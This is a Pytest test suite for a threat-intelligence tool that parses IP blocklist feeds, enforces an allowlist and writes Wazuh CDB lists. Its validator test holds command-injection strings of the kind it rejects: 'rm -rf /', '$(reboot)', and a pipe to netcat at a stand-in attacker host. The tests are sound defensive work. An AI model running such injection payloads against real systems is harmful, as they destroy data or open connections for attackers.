# Purpose: Unit tests for NetWatch CTI core validation, parsing, CDB writing, and CLI pipeline. Runs on: Developer workstation or CI running Pytest.
"""
NetWatch CTI Core Test Suite (Phase A)
Validates compliance with:
- FR-2.1: Multi-feed parsing (Feodo Tracker, AbuseIPDB, Plaintext).
- FR-2.4: IP address validation, discarding malformed strings, comments, duplicates.
- FR-2.5: Wazuh CDB key-value formatting ('IP:').
- FR-2.7 & 7.3: Atomic file writes preserving pre-existing lists on error.
- FR-4.9 & SR-5: Complete allowlist protection from blacklisting.
- SR-6 & SR-9: Rejection of hostile strings and command injection payloads.
"""

from __future__ import annotations

import os
import tempfile
from pathlib import Path
from unittest.mock import patch

import pytest

from cti.cdb_writer import write_cdb_list
from cti.main import process_feed_text, run_pipeline
from cti.parser import (
    parse_abuseipdb_json,
    parse_feed_content,
    parse_feodo_json,
    parse_plaintext_ips,
)
from cti.validator import is_ip_allowlisted, load_allowlist, validate_ip

FIXTURES_DIR = Path(__file__).parent / "fixtures"


# ==============================================================================
# Validator Tests (FR-2.4, FR-2.12, FR-4.9, SR-6, SR-9)
# ==============================================================================


def test_validator_valid_ips() -> None:
    """Ensure RFC 5737 synthetic documentation addresses are valid."""
    assert validate_ip("198.51.100.1") == "198.51.100.1"
    assert validate_ip(" 203.0.113.55 \n") == "203.0.113.55"
    assert validate_ip("2001:db8::1") == "2001:db8::1"


def test_validator_malformed_and_injection_payloads() -> None:
    """Ensure malicious command injections and invalid strings are discarded (SR-6, SR-9)."""
    assert validate_ip("not-an-ip") is None
    assert validate_ip("999.999.999.999") is None
    assert validate_ip("198.51.100.1; rm -rf /") is None
    assert validate_ip("$(reboot)") is None
    assert validate_ip("198.51.100.1 | nc attacker 4444") is None
    assert validate_ip("") is None
    assert validate_ip("   ") is None
    assert validate_ip("# 198.51.100.1") is None


def test_validator_non_routable_scopes() -> None:
    """Verify loopback, multicast, and unspecified IPs are dropped."""
    assert validate_ip("127.0.0.1") is None
    assert validate_ip("::1") is None
    assert validate_ip("224.0.0.1") is None
    assert validate_ip("0.0.0.0") is None
    assert validate_ip("169.254.1.1") is None  # link-local


def test_validator_private_ip_configurability() -> None:
    """Verify private IPs are dropped by default, but allowed when configured for lab tests."""
    # Production mode (default): drop private ranges
    assert validate_ip("192.168.1.10", allow_private=False) is None
    assert validate_ip("10.0.0.5", allow_private=False) is None
    assert validate_ip("172.16.0.1", allow_private=False) is None

    # Lab testing mode: allow private range
    assert validate_ip("192.168.1.10", allow_private=True) == "192.168.1.10"
    assert validate_ip("10.0.0.5", allow_private=True) == "10.0.0.5"
    assert validate_ip("172.16.0.1", allow_private=True) == "172.16.0.1"


def test_validator_allowlist_filtering() -> None:
    """Ensure allowlisted addresses and subnets are never validated (FR-4.9, SR-5)."""
    allowlist_file = FIXTURES_DIR / "sample_allowlist.txt"
    allowlist = load_allowlist(str(allowlist_file))

    # Single host matches in allowlist
    assert validate_ip("192.0.2.1", allow_private=True, allowlist=allowlist) is None
    assert validate_ip("192.0.2.2", allow_private=True, allowlist=allowlist) is None
    assert validate_ip("203.0.113.254", allow_private=True, allowlist=allowlist) is None

    # Subnet match (192.0.2.128/25)
    assert validate_ip("192.0.2.130", allow_private=True, allowlist=allowlist) is None
    assert validate_ip("192.0.2.200", allow_private=True, allowlist=allowlist) is None

    # Not in allowlist
    assert validate_ip("198.51.100.99", allow_private=True, allowlist=allowlist) == "198.51.100.99"


# ==============================================================================
# Parser Tests (FR-2.1, FR-2.2, FR-7.4)
# ==============================================================================


def test_parse_feodo_json_fixture() -> None:
    """Verify Feodo Tracker JSON parsing and normalization."""
    feodo_path = FIXTURES_DIR / "sample_feodo.json"
    content = feodo_path.read_text(encoding="utf-8")
    records = parse_feodo_json(content)

    assert len(records) >= 5
    ips = [r["ip"] for r in records]
    assert "198.51.100.10" in ips
    assert "198.51.100.11" in ips

    # Check date extraction
    r1 = next(r for r in records if r["ip"] == "198.51.100.10")
    assert r1["first_seen_or_last_reported"] == "2026-02-14 09:12:00"
    assert r1["source"] == "feodo_tracker"


def test_parse_abuseipdb_json_fixture() -> None:
    """Verify AbuseIPDB JSON parsing and normalization."""
    abuse_path = FIXTURES_DIR / "sample_abuseipdb.json"
    content = abuse_path.read_text(encoding="utf-8")
    records = parse_abuseipdb_json(content)

    assert len(records) >= 5
    ips = [r["ip"] for r in records]
    assert "203.0.113.20" in ips
    assert "203.0.113.21" in ips

    r1 = next(r for r in records if r["ip"] == "203.0.113.20")
    assert r1["first_seen_or_last_reported"] == "2026-04-10T08:30:00+00:00"
    assert r1["source"] == "abuseipdb"


def test_parse_plaintext_ips() -> None:
    """Verify newline-delimited plaintext feed parsing."""
    sample = """
    # Comments should be ignored
    198.51.100.1
    198.51.100.2 # inline comment

    203.0.113.9
    """
    records = parse_plaintext_ips(sample, "test_plain")
    assert len(records) == 3
    assert [r["ip"] for r in records] == ["198.51.100.1", "198.51.100.2", "203.0.113.9"]


def test_parser_dispatch_unregistered() -> None:
    """Verify ValueError is raised for unregistered parser types."""
    with pytest.raises(ValueError, match="Unsupported parser type"):
        parse_feed_content("{}", "non_existent_parser", "test")


# ==============================================================================
# CDB Writer Tests (FR-2.5, FR-2.7, Rule 2)
# ==============================================================================


def test_write_cdb_list_format_and_deduplication(tmp_path: Path) -> None:
    """Verify CDB list is written in 'IP:' format and deduplicated/sorted."""
    target_file = tmp_path / "blacklisted-ips"
    input_ips = ["203.0.113.5", "198.51.100.1", "203.0.113.5", "198.51.100.2"]

    count = write_cdb_list(str(target_file), input_ips)
    assert count == 3
    assert target_file.is_file()

    lines = target_file.read_text(encoding="utf-8").splitlines()
    assert lines == [
        "198.51.100.1:",
        "198.51.100.2:",
        "203.0.113.5:",
    ]


def test_write_cdb_list_atomic_failure_preserves_old(tmp_path: Path) -> None:
    """Verify atomic write leaves existing file untouched if an error occurs (FR-2.7, 7.3)."""
    target_file = tmp_path / "blacklisted-ips"
    initial_content = "192.0.2.99:\n"
    target_file.write_text(initial_content, encoding="utf-8")

    # Simulate error during fsync
    with patch("os.fsync", side_effect=OSError("Disk write error")):
        with pytest.raises(OSError):
            write_cdb_list(str(target_file), ["198.51.100.1"])

    # Target file must still have original contents
    assert target_file.read_text(encoding="utf-8") == initial_content


# ==============================================================================
# End-to-End Pipeline & CLI Tests
# ==============================================================================


def test_pipeline_dry_run(tmp_path: Path) -> None:
    """Verify dry-run mode processes indicators without writing output file."""
    output_target = tmp_path / "blacklisted-ips"
    feodo_path = FIXTURES_DIR / "sample_feodo.json"

    exit_code = run_pipeline(
        config={"settings": {}},
        input_file=str(feodo_path),
        output_override=str(output_target),
        allow_private_override=False,
        dry_run=True,
    )

    assert exit_code == 0
    assert not output_target.exists()


def test_pipeline_offline_file_with_allowlist(tmp_path: Path) -> None:
    """Verify offline file ingestion correctly skips allowlisted addresses and writes CDB list."""
    output_target = tmp_path / "blacklisted-ips"
    abuse_path = FIXTURES_DIR / "sample_abuseipdb.json"
    allowlist_path = FIXTURES_DIR / "sample_allowlist.txt"

    exit_code = run_pipeline(
        config={"settings": {}},
        input_file=str(abuse_path),
        output_override=str(output_target),
        allowlist_override=str(allowlist_path),
        allow_private_override=False,
        dry_run=False,
    )

    assert exit_code == 0
    assert output_target.is_file()

    content = output_target.read_text(encoding="utf-8")
    lines = content.splitlines()

    # Valid malicious IPs must be present
    assert "203.0.113.20:" in lines
    assert "203.0.113.21:" in lines

    # Allowlisted IP (192.0.2.1) must NOT be present
    assert "192.0.2.1:" not in lines

    # Malformed injection attempt must NOT be present
    assert not any("bad-data" in line for line in lines)
    assert not any("hacked" in line for line in lines)
